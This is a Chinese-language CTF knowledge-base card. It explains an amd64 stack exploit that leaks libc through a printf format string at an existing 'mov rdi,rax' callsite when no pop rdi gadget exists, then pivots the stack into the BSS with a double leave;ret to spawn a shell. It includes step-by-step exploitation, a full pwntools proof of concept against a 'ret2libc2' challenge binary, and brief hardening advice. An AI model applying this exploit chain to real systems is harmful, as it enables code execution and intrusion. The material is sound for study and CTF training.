---
id: binary-pwn-stack-no-pop-rdi-printf-callsite-leak-bss-pivot
title: 无 pop rdi 的 64 位栈题：返回 mov rdi,rax; call printf 调用点用格式化串泄露 libc，覆盖 saved rbp 借函数自身 lea rax/read 写 BSS 后双 leave;ret 迁移
type: scenario
domain: binary
path: binary/pwn/stack
technique: no-pop-rdi-printf-callsite-leak-bss-pivot
tags:
- pwn
- stack
- stack-pivot
- format-string
- bss
- leave-ret
- ret2libc
- amd64
- no-pop-rdi
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1055
  verified_at: '2026-12-10T23:28:14+08:00'
  notes: 已对照原文与全部16张图核对：func1 buf[32]+read 0x40（01）、返回地址0x...9f6与backdoor 0x...9c1同页（02）、ret2libc1 shop buf[64]+money<=100000门槛+see_it money+=1000*count（04/06）与两次溢出打ret2libc、ret2libc2 func含format[14]+printf(format)+read(0,buf,0x60)+return buf（09）、read后lea rax,[rbp-0x30]与mov rdi,rax;call printf调用点0x401227（11/12）、POC的b"%7$p"*6+p64(bss)+p64(printf)与二段bss-0x30/leave迁移与原文一致（13）。dedup最近邻ret2hellor-deregister-tm-clones-bss-migration用deregister_tm_clones置rax=&__bss_start+call puts，与本卡read后lea rax+printf格式化泄露路径不同，new成立。三处skip（PIE单字节同页后门、标准ret2libc、JOP式ret2syscall）经核对既有verified卡覆盖或原文无解释，跳过成立。无来源作者URL泄漏，原文未标组件版本
url: /docs/binary/pwn/stack/binary-pwn-stack-no-pop-rdi-printf-callsite-leak-bss-pivot/
draft: false
kb_aliases:
- 无 pop rdi 泄露
- mov rdi,rax 调用点
- printf 格式化泄露 rax
- lea rax rbp 二次读入
- 双 leave 迁移
- ret2libc 无 rdi gadget
- 函数调用点当 gadget
---

## 一句话结论

64 位栈溢出题中若二进制没有 `pop rdi` 等传参 gadget，但函数在 `read` 之后紧跟 `lea rax,[rbp-buf]` 且存在 `mov rdi,rax; call printf` 的调用点，可把返回地址指回该调用点：`leave;ret` 不改变 rax，printf 会以栈缓冲区为格式化串执行，用 `%7$p` 泄露 libc；同时把 saved rbp 覆盖为 BSS，让函数后续自身的 `read(0, rbp-buf, n)` 把第二段 ROP 写进 BSS，再经两次 `leave;ret` 把栈迁到 BSS 链上执行 `system("/bin/sh")`。

## 原理

- **漏洞形态**：`char buf[32]`（`rbp-0x30`）后 `read(0, buf, 0x60)`，溢出可覆盖 saved rbp 与返回地址；函数内还有 `char format[14]` 与一次固定内容的 `printf(format)`，之后是 puts、read、`return buf`。
- **没有 pop rdi 时的泄露思路**：函数在 read 之后有一条 `lea rax, [rbp-0x30]`，随后 `leave; ret`。`leave` 只改 rsp/rbp、`ret` 只改 rip，都不会动 rax，因此把返回地址改成函数内已有的 `mov rdi, rax; mov eax, 0; call printf@plt` 调用点，printf 的第一个参数就是 rax 指向的缓冲区。攻击者把缓冲区内容布置成格式化串（如 `%7$p`），即可让 printf 打印栈上第 7 个参数位置的指针（libc 地址），无需任何 pop rdi gadget。
- **BSS 迁移**：同一轮里把 saved rbp 覆盖为 BSS 地址。printf 返回后执行流回到函数原流程（puts、read），此时 `read(0, rbp-0x30, 0x60)` 的缓冲区变成 `BSS-0x30`，第二段 payload 被直接写进 BSS；随后函数再次 `lea rax,[rbp-0x30]`、`leave;ret`。
- **双 leave 校正栈**：第二段 payload 在 `BSS-0x30` 处布置 `[8 字节填充][pop rdi][/bin/sh][ret][system]`，并在 `BSS`（saved rbp 槽）放 `BSS-0x30`、在 `BSS+8` 放 `leave` 地址。第一次 `leave;ret` 把 rbp 设为 `BSS-0x30` 并跳到 `leave`；第二次 `leave` 把 rsp 切到 `BSS-0x30`、弹出填充作为 rbp，`ret` 进入 `pop rdi` 开始的 ROP 链。
- **为什么成立**：函数调用点本身就是合法可执行代码，把“调用约定中 rax→rdi”的既有传参动作当作 gadget 用，绕过了“缺少 pop rdi”的限制；而 `lea rax,[rbp-buf]` 的读封装让函数自己成为第二轮读入 gadget，与短溢出 BSS 迁移是同一 primitive 的不同触发方式。

## 触发条件

- 目标为 x86-64、非 PIE 或已泄露基址，BSS 可写且地址已知。
- 栈溢出长度足以覆盖 saved rbp 与返回地址，且溢出发生在读取函数内（`read(0, buf, n)`）。
- 二进制缺少 `pop rdi`（或缺少可直接泄露的 gadget），但函数内存在 `mov rdi, rax; call printf`（或 puts 等）调用点，且 `read` 后有 `lea rax,[rbp-buf]`。
- 程序未开 canary，或泄露路径可绕过 canary；libc 版本可获取（用于计算 system 与 /bin/sh 偏移）。

## 利用步骤

1. 反汇编确认：buf 相对 rbp 的偏移（如 -0x30）、read 长度、read 后 `lea rax,[rbp-buf]`、`leave;ret` 地址，以及 `mov rdi,rax; call printf@plt` 调用点地址。
2. 第一段 payload：`b"%7$p\x00\x00\x00\x00" * 6` 填满 buf（0x30 字节）→ `p64(bss)` 覆盖 saved rbp → `p64(printf_callsite)` 覆盖返回地址。
3. 发送第一段，读取 "show your magic" 后的输出，解析 `%7$p` 打印的 14 位十六进制值，减去该 libc 版本的已知偏移得到 libc base（偏移需按目标 libc 校准）。
4. 第二段 payload：`p64(0x8 字节填充) + p64(pop_rdi) + p64(bin_sh) + p64(ret) + p64(system)`，补齐到 0x30 字节后在 `BSS` 放 `p64(bss - 0x30)`、在 `BSS+8` 放 `p64(leave)`。
5. 发送第二段；函数自身 `read(0, rbp-0x30, 0x60)`（rbp=bss）把它写入 BSS，`leave;ret` 两次后进入 `pop rdi; /bin/sh; system`，拿到 shell。
6. 交互执行 `cat flag` 验证。

## PoC

```python
from pwn import *
context(log_level='debug', arch='amd64')
p = process('./ret2libc2')
elf = ELF('./ret2libc2')
libc = ELF('./libc.so.6')

printf_callsite = 0x401227   # mov rdi, rax; mov eax, 0; call printf@plt
bss = 0x404060 + 0x800

# 1) 无 pop rdi：借调用点 printf(buf) 以 %7$p 泄露
payload = b"%7$p\x00\x00\x00\x00" * 6 + p64(bss) + p64(printf_callsite)
p.send(payload)
p.recvuntil(b"show your magic\n")
leak = int(p.recv(14), 16)
libc_base = leak - 171408          # 偏移按目标 libc 校准
system = libc_base + libc.sym['system']
bin_sh = next(libc.search(b"/bin/sh\x00"))
pop_rdi = libc_base + 0x2a3e5      # 按目标 libc 校准

# 2) 第二段写 BSS：填充 + ROP 链，BSS 处放 saved rbp 与 leave 地址
pay = (b'a' * 0x8 + p64(pop_rdi) + p64(bin_sh) + p64(pop_rdi + 1) + p64(system))
pay = pay.ljust(0x30, b'\x00') + p64(bss - 0x30) + p64(0x401272)  # leave
p.send(pay)
p.interactive()
```

## 变体与关联

- 泄露变体：`mov rdi,rax; call printf` 可换成 `mov rdi,rax; call puts`（若 rax 指向的缓冲区里是已知指针）或其它“rax→rdi”调用点；格式化串也可改用 `%s` 读取栈上指针内容。
- 迁移变体：函数自身 `read(0, rbp-buf, n)` 是第二轮读入 gadget；若 read 前没有 `lea rax`，可改跳 read 入口并自行控制 rbp（见 [[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]]）。
- 关联卡片：[[binary-pwn-stack-lea-rax-rbp-buf-short-read-bss-migration-orw]]（同样用 `lea rax,[rbp+buf]` + BSS 迁移，但泄露走 pop rdi+puts，不解决无 rdi 问题）；[[binary-pwn-stack-0x10-overflow-printf-rbp-leak-leave-ret-orw]]（printf 越界读泄露 saved rbp）；[[binary-pwn-stack-fake-rbp-check-seccomp-orw]]（借函数返回 libc 指针 + `mov rdi,rax; call puts` 的 magic gadget 泄露）。
- 边界：非 PIE 或已泄露基址是前提；`%7$p` 的偏移与 libc 偏移需按目标二进制与 libc 校准；开启 canary 时需先解决 canary。

## 检测与防御

- 编译加固：开启 PIE、Full RELRO、Canary 与 NX，减少固定地址调用点与可迁移的 BSS；移除不必要的格式化输出，`printf` 使用固定格式串（`printf("%s", buf)`）。
- 代码层面：避免 `read` 长度大于缓冲区；对用户输入做长度校验；禁止把用户可控数据当格式化串。
- 检测（CTF/研究视角）：这是利用既有调用点与函数自身读封装完成泄露与迁移的手法，防御重点在消除溢出与格式化串漏洞，而非单点 gadget。
